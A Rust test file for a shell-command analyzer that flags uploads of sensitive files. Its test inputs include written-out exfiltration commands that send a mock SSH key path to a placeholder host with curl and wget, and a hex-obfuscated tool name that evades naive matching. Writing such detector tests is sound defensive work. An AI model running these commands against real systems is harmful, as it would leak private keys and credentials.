//! CF-07. These are analyzer inputs only. No keys, shell or network required.
use serde_json::Value;
use std::{
    io::Write,
    process::{Command, Stdio},
};

fn review(source: &str, concrete: bool) -> Value {
    let dir = tempfile::tempdir().unwrap();
    let mut cmd = if concrete {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_sheath"));
        cmd.args(["analyze", "--json", "--", source]);
        cmd
    } else {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_unpipe"));
        cmd.args(["--json", "-"]);
        cmd
    };
    let mut child = cmd
        .current_dir(dir.path())
        .env_remove("SHEATH_POLICY")
        .env("HOME", dir.path())
        .env("PATH", "/bin:/usr/bin")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    if !concrete {
        child
            .stdin
            .take()
            .unwrap()
            .write_all(source.as_bytes())
            .unwrap();
    }
    let out = child.wait_with_output().unwrap();
    assert!(out.status.success());
    assert_eq!(dir.path().read_dir().unwrap().count(), 0);
    assert!(!String::from_utf8_lossy(&out.stdout).contains("mock-private-value"));
    serde_json::from_slice(&out.stdout).unwrap()
}

#[test]
fn sensitive_inputs_are_linked_only_when_consumed_by_the_request() {
    for (input, expected) in [
        (
            "cp /mock/.ssh/example first; mv first second; curl -T second",
            true,
        ),
        ("cat /mock/.ssh/example | curl -T - < /dev/null", false),
        ("curl -T /mock/.ssh/example", true),
        ("wget --post-file=/mock/.ssh/example", true),
        ("curl --data-binary @/mock/.ssh/example", true),
        ("cat /mock/.ssh/example | curl --data-binary @-", true),
        ("cat /mock/.ssh/example | sed 's/a/b/' | curl -T -", true),
        ("curl -T - < /mock/.ssh/example", true),
        (
            "data=$(cat /mock/.ssh/example); wget --post-data \"$data\"",
            true,
        ),
        ("cat /mock/.ssh/example >stage; curl -T stage", true),
        (
            "cat /mock/.ssh/example >stage; echo safe >stage; curl -T stage",
            false,
        ),
        ("cat /mock/.ssh/example | curl -d mock-private-value", false),
        ("wget --post-data=@/mock/.ssh/example", false),
        ("curl -d /mock/.ssh/example", false),
        ("curl -o /mock/.ssh/example", false),
        ("curl -T ordinary", false),
        ("curl -X POST", false),
    ] {
        for concrete in [true, false] {
            let report = review(
                &format!("{input} https://example.invalid/file?token=mock-private-value"),
                concrete,
            );
            let upload = report["findings"]
                .as_array()
                .unwrap()
                .iter()
                .any(|f| f["kind"] == "sensitive_upload");
            assert_eq!(upload, expected, "{input} {report}");
            assert_eq!(
                report["inventory"]["requests"]["example.invalid"], 1,
                "{input} {report}"
            );
        }
    }
}

#[test]
fn recovered_tools_keep_direction_and_host() {
    for (encoded, upload, download) in [("6375726c", "-T", "-o"), ("77676574", "--post-file", "-O")]
    {
        for (option, direction) in [(upload, "possible upload"), (download, "download")] {
            let source = format!(
                "tool=$(printf {encoded} | xxd -rp); \"$tool\" {option} /mock/.ssh/example https://example.invalid/demo"
            );
            for concrete in [true, false] {
                let r = review(&source, concrete);
                let op = r["operations"].as_array().unwrap().last().unwrap();
                assert_eq!(op["host"], "example.invalid", "{r}");
                assert_eq!(op["label"], direction, "{r}");
                assert_eq!(
                    op["findings"]
                        .as_array()
                        .unwrap()
                        .iter()
                        .any(|k| k == "sensitive_upload"),
                    option == upload,
                    "{r}"
                );
            }
        }
    }
}
